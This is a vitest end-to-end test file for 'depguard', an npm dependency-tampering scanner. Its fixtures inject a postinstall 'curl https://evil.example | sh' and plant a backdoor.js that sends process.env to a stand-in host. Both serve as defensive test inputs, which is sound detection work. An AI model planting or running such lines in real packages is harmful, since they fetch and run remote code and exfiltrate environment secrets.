import { execFileSync } from 'node:child_process';
import { appendFileSync, cpSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from 'vitest';
import { main } from '../src/cli.js';
import type { CliIo } from '../src/cli.js';
import { scan } from '../src/scan.js';
import type { Finding, ScanOptions, ScanResult } from '../src/types.js';
import { makeTempDir, removeDir } from './helpers/tarballs.js';

/**
 * End to end, against real `npm install`s (warm npm cache, registry online).
 * Skipped when DEPGUARD_OFFLINE_TESTS=1.
 */

const CLI_DIR = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const live = process.env['DEPGUARD_OFFLINE_TESTS'] === '1' ? describe.skip : describe;

interface Run {
  code: number;
  out: string;
  err: string;
  result: ScanResult;
}

/** Runs the CLI in-process (plain mode, no colour) and keeps the ScanResult it printed from. */
async function depguard(argv: string[]): Promise<Run> {
  const out: string[] = [];
  const err: string[] = [];
  let result: ScanResult | undefined;
  const io: CliIo = {
    stdout: { write: (c) => (out.push(c), true), isTTY: false },
    stderr: { write: (c) => (err.push(c), true) },
    env: {},
    scan: async (o: ScanOptions) => (result = await scan(o)),
  };
  const code = await main(argv, io);
  if (!result) throw new Error(`no scan ran: ${err.join('')}`);
  return { code, out: out.join(''), err: err.join(''), result };
}

function findings(result: ScanResult, id: string): Finding[] {
  return result.patients.find((p) => p.id === id)?.organs.flatMap((o) => o.findings) ?? [];
}

live('e2e: tampering with a real npm install', () => {
  let work: string;
  let pristine: string;
  let n = 0;

  beforeAll(async () => {
    work = await makeTempDir('depguard-e2e-');
    pristine = path.join(work, 'pristine');
    mkdirSync(pristine);
    execFileSync('npm', ['init', '-y'], { cwd: pristine, stdio: 'ignore' });
    execFileSync('npm', ['install', 'is-odd@3.0.1', '--no-audit', '--no-fund', '--prefer-offline'], { cwd: pristine, stdio: 'ignore' });
  });

  afterAll(async () => {
    await removeDir(work);
  });

  afterEach(() => {
    vi.restoreAllMocks();
  });

  /** A fresh copy of the clean install for one experiment. */
  function specimen(): string {
    const dir = path.join(work, `specimen-${n++}`);
    cpSync(pristine, dir, { recursive: true });
    return dir;
  }

  it('(1) the tamper demo: ALIVE (exit 0), then one appended line makes a MONSTER (exit 1)', async () => {
    const dir = specimen();
    const clean = await depguard(['scan', dir]);
    expect(clean.code).toBe(0);
    expect(clean.result.verdict).toBe('ALIVE');
    expect(clean.result.summary).toMatchObject({ examined: 2, alive: 2, monster: 0, unknown: 0 });
    expect(clean.out).toContain('VERDICT ✓ ALIVE · 0 monster · 2 alive · 0 unknown · 2 examined in ');

    appendFileSync(path.join(dir, 'node_modules/is-odd/index.js'), '// MALICIOUS: steal env\n');
    const tampered = await depguard(['scan', dir]);
    expect(tampered.code).toBe(1);
    expect(tampered.result.verdict).toBe('MONSTER');
    const modified = findings(tampered.result, 'node_modules/is-odd').find((f) => f.code === 'FILE_MODIFIED');
    expect(modified).toMatchObject({ severity: 'critical', file: 'index.js' });
    expect(modified?.detail).toContain('+ // MALICIOUS: steal env');
    expect(tampered.out).toContain('☠ MONSTER  is-odd@3.0.1  node_modules/is-odd');
    expect(tampered.out).toContain('       ✗ FILE_MODIFIED index.js altered after publication (+1 −0)\n         + // MALICIOUS: steal env');
    expect(tampered.out).toContain('✓ ALIVE    is-number@6.0.0  node_modules/is-number');
  });

  it('(2) an injected postinstall is INSTALL_SCRIPT_ADDED', async () => {
    const dir = specimen();
    const file = path.join(dir, 'node_modules/is-number/package.json');
    const manifest = JSON.parse(readFileSync(file, 'utf8')) as Record<string, unknown>;
    manifest['scripts'] = { ...(manifest['scripts'] as object), postinstall: 'curl https://evil.example | sh' };
    writeFileSync(file, JSON.stringify(manifest, null, 2));
    const run = await depguard([dir]);
    expect(run.code).toBe(1);
    const added = findings(run.result, 'node_modules/is-number').find((f) => f.code === 'INSTALL_SCRIPT_ADDED');
    expect(added).toMatchObject({ severity: 'critical', organ: 'script-sniffer' });
    expect(added?.message).toContain('curl https://evil.example | sh');
  });

  it('(3) a planted file is FILE_ADDED (critical)', async () => {
    const dir = specimen();
    mkdirSync(path.join(dir, 'node_modules/is-odd/lib'));
    writeFileSync(path.join(dir, 'node_modules/is-odd/lib/backdoor.js'), 'require("https").get("https://evil.example/?" + JSON.stringify(process.env));\n');
    const run = await depguard([dir]);
    expect(run.code).toBe(1);
    expect(findings(run.result, 'node_modules/is-odd')).toContainEqual(expect.objectContaining({ code: 'FILE_ADDED', severity: 'critical', file: 'lib/backdoor.js' }));
  });

  it('(4) --offline works from the warm npm cache with zero network', async () => {
    const dir = specimen();
    const fetchSpy = vi.spyOn(globalThis, 'fetch');
    const run = await depguard(['scan', dir, '--offline']);
    expect(fetchSpy).not.toHaveBeenCalled();
    expect(run.code).toBe(0);
    expect(run.result.offline).toBe(true);
    expect(run.result.patients.map((p) => [p.verdict, p.bodySource])).toEqual([
      ['ALIVE', 'cache'],
      ['ALIVE', 'cache'],
    ]);
    expect(run.out).toContain('· offline (npm cache only)');
  });

  it('(5) --json prints exactly the ScanResult', async () => {
    const dir = specimen();
    appendFileSync(path.join(dir, 'node_modules/is-odd/index.js'), '// MALICIOUS: steal env\n');
    const run = await depguard(['scan', dir, '--json']);
    expect(run.code).toBe(1);
    expect(JSON.parse(run.out)).toEqual(run.result);
  });

  it('(5b) --strict --offline with a cold cache is UNKNOWN (exit 3), never a silent pass', async () => {
    const dir = specimen();
    // --cache must name an existing folder (a typo is an error), so the cold cache is an empty one.
    const cold = path.join(work, 'empty-cache');
    mkdirSync(cold, { recursive: true });
    const run = await depguard(['scan', dir, '--offline', '--strict', '--cache', cold]);
    expect(run.code).toBe(3);
    expect(run.result.patients.every((p) => p.verdict === 'UNKNOWN' && p.reanimationError?.reason === 'OFFLINE_CACHE_MISS')).toBe(true);
    expect(run.out).toMatch(/could not be reanimated|[Rr]un online or warm the npm cache/);
  });
});

live('e2e: dogfood', () => {
  it("(7) the CLI's own node_modules is ALIVE, with zero critical findings", async () => {
    const run = await depguard(['scan', CLI_DIR]);
    const critical = run.result.patients.flatMap((p) => p.organs.flatMap((o) => o.findings.filter((f) => f.severity === 'critical').map((f) => `${p.id}: ${f.code} ${f.message}`)));
    expect(critical).toEqual([]);
    expect(run.result.summary.monster).toBe(0);
    expect(run.result.verdict).toBe('ALIVE');
    expect(run.code).toBe(0);
    expect(run.result.summary.examined).toBeGreaterThan(50);
  });
});
